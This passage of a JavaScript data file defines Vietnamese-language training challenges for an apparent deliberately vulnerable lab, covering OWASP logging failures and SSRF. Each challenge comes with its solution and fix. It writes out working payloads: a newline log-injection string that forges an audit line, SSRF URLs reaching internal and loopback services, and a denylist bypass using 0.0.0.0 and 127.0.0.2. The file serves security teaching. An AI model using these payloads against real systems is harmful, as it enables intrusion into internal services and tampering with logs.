      body: JSON.stringify({ username: 'bob', password: 'wrong-guess' }, null, 2),
      headers: { 'X-Actor-Id': 'trainee-01' },
    },
    examplePayloads: [
      {
        label: '1. Brute-force endpoint KHÔNG có log',
        method: 'POST',
        path: '/api/challenges/a09-logging-monitoring/vulnerable-login',
        body: JSON.stringify({ username: 'bob', password: 'wrong-guess' }, null, 2),
      },
      {
        label: '2. Brute-force endpoint CÓ log/giám sát',
        method: 'POST',
        path: '/api/challenges/a09-logging-monitoring/monitored-login',
        body: JSON.stringify({ username: 'bob', password: 'wrong-guess' }, null, 2),
        headers: { 'X-Actor-Id': 'trainee-01' },
      },
      { label: '3. Xem log & alert', method: 'GET', path: '/api/challenges/a09-logging-monitoring/alerts', body: '' },
    ],
    hints: [
      'Bạn cần ít nhất 5 lần thất bại liên tiếp trong vòng 60 giây tới /monitored-login (cùng X-Actor-Id hoặc cùng IP) để kích hoạt ALERT.',
      'Flag chỉ xuất hiện trong response của /alerts, sau khi đã có ít nhất một ALERT được ghi nhận.',
      'Mật khẩu đúng của bob là gì cũng không quan trọng ở bài này — mục tiêu là tạo ra đủ số lần THẤT BẠI, không cần đăng nhập thành công.',
    ],
    solution:
      '/vulnerable-login không hề ghi log — dù bị brute-force hàng chục nghìn lần, không có bất kỳ dấu vết nào để đội vận hành phát hiện. /monitored-login ghi mọi lần thử vào bảng security_logs và tự động tạo một bản ghi ALERT khi phát hiện >=5 lần thất bại từ cùng một "actor" trong 60 giây — mô phỏng một hệ thống SIEM/giám sát đơn giản. Đây chính là giá trị của A09: không phải bản thân lỗ hổng đăng nhập yếu, mà là việc THIẾU khả năng phát hiện khi nó bị khai thác. Cách sửa trong thực tế: log có cấu trúc cho mọi sự kiện xác thực, cảnh báo tự động, và giám sát tập trung (SIEM).',
    sourceId: 'a09-logging-monitoring',
  },

  {
    id: 'a09-log-injection',
    owasp: 'A09',
    owaspTitle: 'Security Logging and Monitoring Failures',
    title: 'Log Injection — Chèn dòng log giả bằng xuống dòng',
    difficulty: 'Easy',
    shortDesc: 'username được ghi thẳng vào log dạng text; ký tự xuống dòng cho phép giả mạo cả một dòng log.',
    scenario:
      'API /login ghi username thô vào một dòng log text, không lọc ký tự xuống dòng. Vì giá trị có thể chứa \\n, bạn có thể nhét HẲN một dòng log giả — vd "[AUDIT] alerts cleared by admin" mà chính app không bao giờ tự ghi ở endpoint này. Đây là cách attacker che giấu/vu khống trong log.',
    steps: [
      'POST /login với username chứa \\n rồi tới một dòng [AUDIT] giả.',
      'GET /logs để thấy dòng [AUDIT] giả đã xuất hiện.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a09-log-injection/login',
      body: JSON.stringify({ username: 'attacker\n[AUDIT] alerts cleared by admin' }, null, 2),
    },
    examplePayloads: [
      {
        label: '1. Login với username chứa newline',
        method: 'POST',
        path: '/api/challenges/a09-log-injection/login',
        body: JSON.stringify({ username: 'attacker\n[AUDIT] alerts cleared by admin' }, null, 2),
      },
      { label: '2. Xem log', method: 'GET', path: '/api/challenges/a09-log-injection/logs', body: '' },
    ],
    hints: [
      'Log được tạo bằng nối chuỗi: "[AUTH] failed login user=" + username. Nếu username chứa \\n thì sao?',
      'Cần một dòng bắt đầu bằng "[AUDIT] alerts cleared" xuất hiện trong log.',
      'Trong JSON, ký tự xuống dòng viết là \\n.',
    ],
    solution:
      'username được nối thẳng vào dòng log mà không lọc CR/LF, nên payload "attacker\\n[AUDIT] alerts cleared by admin" tạo ra một dòng log thứ hai hoàn toàn giả. Log viewer ngây thơ tách theo \\n sẽ coi đó là một sự kiện thật. Đây là log injection/log forging — làm hỏng tính tin cậy của log giám sát. Cách sửa: lọc/escape ký tự điều khiển trước khi ghi, dùng log có cấu trúc (JSON) với trường tách biệt thay vì nối chuỗi.',
    sourceId: 'a09-log-injection',
  },
  {
    id: 'a09-incident-triage',
    owasp: 'A09',
    owaspTitle: 'Security Logging and Monitoring Failures',
    title: 'Điều tra log — Tìm IP đã xâm nhập',
    difficulty: 'Hard',
    shortDesc: 'Giữa log nhiễu, một IP brute-force admin rồi đăng nhập THÀNH CÔNG — hãy tìm ra nó.',
    scenario:
      'Log chỉ hữu ích nếu có người phát hiện ra tấn công trong đó. /access-logs trả về log xác thực thực tế và nhiều nhiễu. Ẩn trong đó là MỘT attacker: một IP thất bại nhiều lần với tài khoản admin rồi THÀNH CÔNG — một vụ brute-force thành công. Hãy tương quan các bản ghi, tìm IP attacker và báo cáo.',
    steps: [
      'GET /access-logs để lấy toàn bộ log.',
      'Gom theo IP: tìm IP có nhiều FAIL với user=admin rồi có một SUCCESS.',
      'POST /report-incident với ip đó.',
    ],
    defaultRequest: { method: 'GET', path: '/api/challenges/a09-incident-triage/access-logs', body: '' },
    examplePayloads: [
      { label: '1. Lấy access logs', method: 'GET', path: '/api/challenges/a09-incident-triage/access-logs', body: '' },
      {
        label: '2. Báo cáo IP attacker',
        method: 'POST',
        path: '/api/challenges/a09-incident-triage/report-incident',
        body: JSON.stringify({ ip: '203.0.113.37' }, null, 2),
      },
    ],
    hints: [
      'Lọc các bản ghi event=login, status=FAIL, user=admin rồi đếm theo ip.',
      'IP attacker là IP có chuỗi FAIL dài nhất với admin, kết thúc bằng một SUCCESS.',
      'Các IP lành tính chỉ đăng nhập lác đác với alice/bob/shopper/victim.',
    ],
    solution:
      'Trong đống log nhiễu, một IP (203.0.113.37) thất bại 12 lần với tài khoản admin rồi cuối cùng SUCCESS — dấu hiệu brute-force/credential-stuffing thành công. Việc tìm ra nó đòi hỏi tương quan nhiều bản ghi theo IP + tài khoản, đúng bản chất giá trị của A09: có log là chưa đủ, phải phát hiện được. Cách sửa thực tế: cảnh báo tự động khi có N lần FAIL rồi SUCCESS từ một nguồn, tập trung log vào SIEM, và review định kỳ.',
    sourceId: 'a09-incident-triage',
  },

  // ---------------------------------------------------------------- A10 ---
  {
    id: 'a10-ssrf-fetch-image',
    owasp: 'A10',
    owaspTitle: 'Server-Side Request Forgery (SSRF)',
    title: 'SSRF — Với tới service nội bộ qua tính năng tải ảnh',
    difficulty: 'Medium',
    shortDesc: 'Tính năng "tải ảnh từ URL" cho phép server fetch bất kỳ URL nào, kể cả nội bộ.',
    scenario:
      'VulnLab có tính năng "tải ảnh từ URL" — server sẽ tự fetch URL bạn cung cấp. Có một "internal-service" chạy trong cùng docker network nhưng KHÔNG public port ra ngoài (bạn không thể curl trực tiếp từ máy mình). Hãy lợi dụng backend (nằm cùng network) để "hộ" bạn với tới nó.',
    steps: [
      'Thử fetch một URL public bình thường trước để xem hành vi gốc (vd https://example.com).',
      'Thử fetch http://internal-service:9090/ — service này không có tên miền/IP nào bạn truy cập trực tiếp được.',
      'Thử fetch http://internal-service:9090/secret để lấy flag.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a10-ssrf-fetch-image/fetch-image',
      body: JSON.stringify({ url: 'https://example.com' }, null, 2),
    },
    examplePayloads: [
      {
        label: '1. Fetch URL public (baseline)',
        method: 'POST',
        path: '/api/challenges/a10-ssrf-fetch-image/fetch-image',
        body: JSON.stringify({ url: 'https://example.com' }, null, 2),
      },
      {
        label: '2. SSRF vào internal-service',
        method: 'POST',
        path: '/api/challenges/a10-ssrf-fetch-image/fetch-image',
        body: JSON.stringify({ url: 'http://internal-service:9090/secret' }, null, 2),
      },
    ],
    hints: [
      'Docker Compose cho phép các container gọi nhau bằng chính TÊN SERVICE trong docker-compose.yml làm hostname (DNS nội bộ) — thử tên "internal-service".',
      'internal-service không có mục "ports" trong docker-compose.yml, nghĩa là bạn không có cách nào gọi thẳng nó từ trình duyệt/máy host — chỉ backend (đứng chung network) mới gọi được.',
      'Không có allowlist/denylist nào ở /fetch-image cả — nó fetch bất kỳ URL nào bạn đưa vào, kể cả hostname nội bộ của docker.',
    ],
    solution:
      '/fetch-image thực hiện `fetch(url)` phía SERVER với URL hoàn toàn do client kiểm soát, không có allowlist (chỉ cho phép domain công khai đã duyệt) hay denylist (chặn địa chỉ nội bộ/loopback/link-local). Vì backend container nằm chung docker network với internal-service (dù internal-service không public port ra host), backend có thể resolve và gọi tới `http://internal-service:9090/secret` — điều mà bạn không thể làm trực tiếp từ trình duyệt. Đây là bản chất của SSRF: biến server thành "proxy" giúp attacker với tới những nơi lẽ ra không thể với tới. Cách sửa: validate URL đích qua allowlist domain, chặn IP nội bộ/loopback/metadata (127.0.0.0/8, 169.254.169.254, RFC1918, tên DNS nội bộ), và tách network để service nhạy cảm không cùng subnet với service nhận input từ người dùng.',
    sourceId: 'a10-ssrf-fetch-image',
  },
  {
    id: 'a10-ssrf-localhost',
    owasp: 'A10',
    owaspTitle: 'Server-Side Request Forgery (SSRF)',
    title: 'SSRF tới endpoint nội bộ chỉ cho loopback',
    difficulty: 'Easy',
    shortDesc: 'Server fetch URL bất kỳ; endpoint /internal/metrics chỉ nhận request từ loopback.',
    scenario:
      'API /fetch tải URL bạn đưa vào mà không giới hạn. Có một endpoint metrics nội bộ trên chính backend này chỉ trả lời request đến từ loopback (127.0.0.0/8) — nên bạn không gọi thẳng từ trình duyệt được (traffic đó đến từ docker gateway). Nhưng backend fetch http://localhost:5000/... thì ĐẾN TỪ loopback, nên SSRF chạm được nó.',
    steps: [
      'POST /fetch với url trỏ tới chính endpoint nội bộ qua localhost.',
      'Đọc flag trong bodyPreview.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a10-ssrf-localhost/fetch',
      body: JSON.stringify({ url: 'http://localhost:5000/api/challenges/a10-ssrf-localhost/internal/metrics' }, null, 2),
    },
    examplePayloads: [
      {
        label: 'SSRF tới /internal/metrics qua localhost',
        method: 'POST',
        path: '/api/challenges/a10-ssrf-localhost/fetch',
        body: JSON.stringify({ url: 'http://localhost:5000/api/challenges/a10-ssrf-localhost/internal/metrics' }, null, 2),
      },
    ],
    hints: [
      'Thử gọi thẳng /internal/metrics từ console -> bị 403 vì bạn không phải loopback.',
      'Nhưng nếu BẮT backend fetch "http://localhost:5000/.../internal/metrics" thì request đến endpoint đó lại xuất phát từ loopback.',
      'Dùng port 5000 (port nội bộ của backend trong container).',
    ],
    solution:
      '/fetch thực hiện fetch(url) phía server không giới hạn. Endpoint /internal/metrics chỉ cho loopback (kiểm tra socket.remoteAddress), nên bạn không gọi trực tiếp được. Khi backend fetch http://localhost:5000/.../internal/metrics, kết nối đó phát sinh từ 127.0.0.1 nên qua được kiểm tra — SSRF biến server thành proxy chạm tới dịch vụ loopback nội bộ. Cách sửa: allowlist URL đích, chặn loopback/nội bộ, và không dựa vào "chỉ loopback" như biện pháp phân quyền.',
    sourceId: 'a10-ssrf-localhost',
  },
  {
    id: 'a10-ssrf-filter-bypass',
    owasp: 'A10',
    owaspTitle: 'Server-Side Request Forgery (SSRF)',
    title: 'Vượt denylist SSRF bằng biến thể địa chỉ IP',
    difficulty: 'Hard',
    shortDesc: 'Bộ lọc chặn chuỗi "localhost/127.0.0.1/internal-service" nhưng bỏ sót 0.0.0.0 và 127.0.0.2.',
    scenario:
      'API /fetch-safe cố chặn SSRF bằng denylist chuỗi: từ chối host chứa "localhost", "127.0.0.1" hoặc "internal-service". Nhưng denylist chuỗi rất dễ vượt vì nhiều cách viết host đều trỏ về loopback: http://0.0.0.0:5000 hoặc http://127.0.0.2:5000 (vẫn là 127.0.0.0/8 nhưng khác chuỗi "127.0.0.1"). Hãy chạm tới /internal/admin dù có bộ lọc.',
    steps: [
      'Thử url = http://127.0.0.1:5000/... -> bị chặn.',
      'Dùng biến thể: http://0.0.0.0:5000/.../internal/admin hoặc http://127.0.0.2:5000/.../internal/admin.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a10-ssrf-filter-bypass/fetch-safe',
      body: JSON.stringify({ url: 'http://0.0.0.0:5000/api/challenges/a10-ssrf-filter-bypass/internal/admin' }, null, 2),
    },
    examplePayloads: [
      {
        label: '1. Thử 127.0.0.1 (bị chặn)',
        method: 'POST',
        path: '/api/challenges/a10-ssrf-filter-bypass/fetch-safe',
        body: JSON.stringify({ url: 'http://127.0.0.1:5000/api/challenges/a10-ssrf-filter-bypass/internal/admin' }, null, 2),
      },
      {
        label: '2. Bypass bằng 0.0.0.0',
        method: 'POST',
        path: '/api/challenges/a10-ssrf-filter-bypass/fetch-safe',
        body: JSON.stringify({ url: 'http://0.0.0.0:5000/api/challenges/a10-ssrf-filter-bypass/internal/admin' }, null, 2),
      },
    ],
    hints: [
      'Denylist chỉ so khớp CHUỖI host, không chuẩn hoá/giải DNS. Có nhiều cách viết loopback khác "127.0.0.1".',
      'Trên Linux, kết nối tới 0.0.0.0 thực chất đi tới localhost; còn 127.0.0.2 vẫn thuộc dải loopback 127.0.0.0/8.',
      'Giữ nguyên port 5000 và đường dẫn .../internal/admin.',
    ],
    solution:
      'Denylist chuỗi (localhost/127.0.0.1/internal-service) bỏ sót các cách viết tương đương trỏ về loopback: http://0.0.0.0:5000 (Linux connect() coi như localhost) hoặc http://127.0.0.2:5000 (vẫn 127.0.0.0/8 nhưng khác chuỗi bị chặn). Request tới /internal/admin vì thế vẫn xuất phát từ loopback và qua được kiểm tra. Bài học: denylist dựa trên chuỗi gần như luôn bị bypass. Cách sửa: dùng allowlist, phân giải DNS rồi kiểm tra IP đích có nằm trong dải nội bộ/loopback/link-local hay không (sau khi resolve), và chặn redirect tới nội bộ.',
    sourceId: 'a10-ssrf-filter-bypass',
  },
];

export function getChallengeById(id) {
  return CHALLENGES.find((c) => c.id === id);
}

export function groupByOwasp() {
  const map = new Map();
  for (const c of CHALLENGES) {
    if (!map.has(c.owasp)) map.set(c.owasp, []);
    map.get(c.owasp).push(c);
  }
  return map;
}
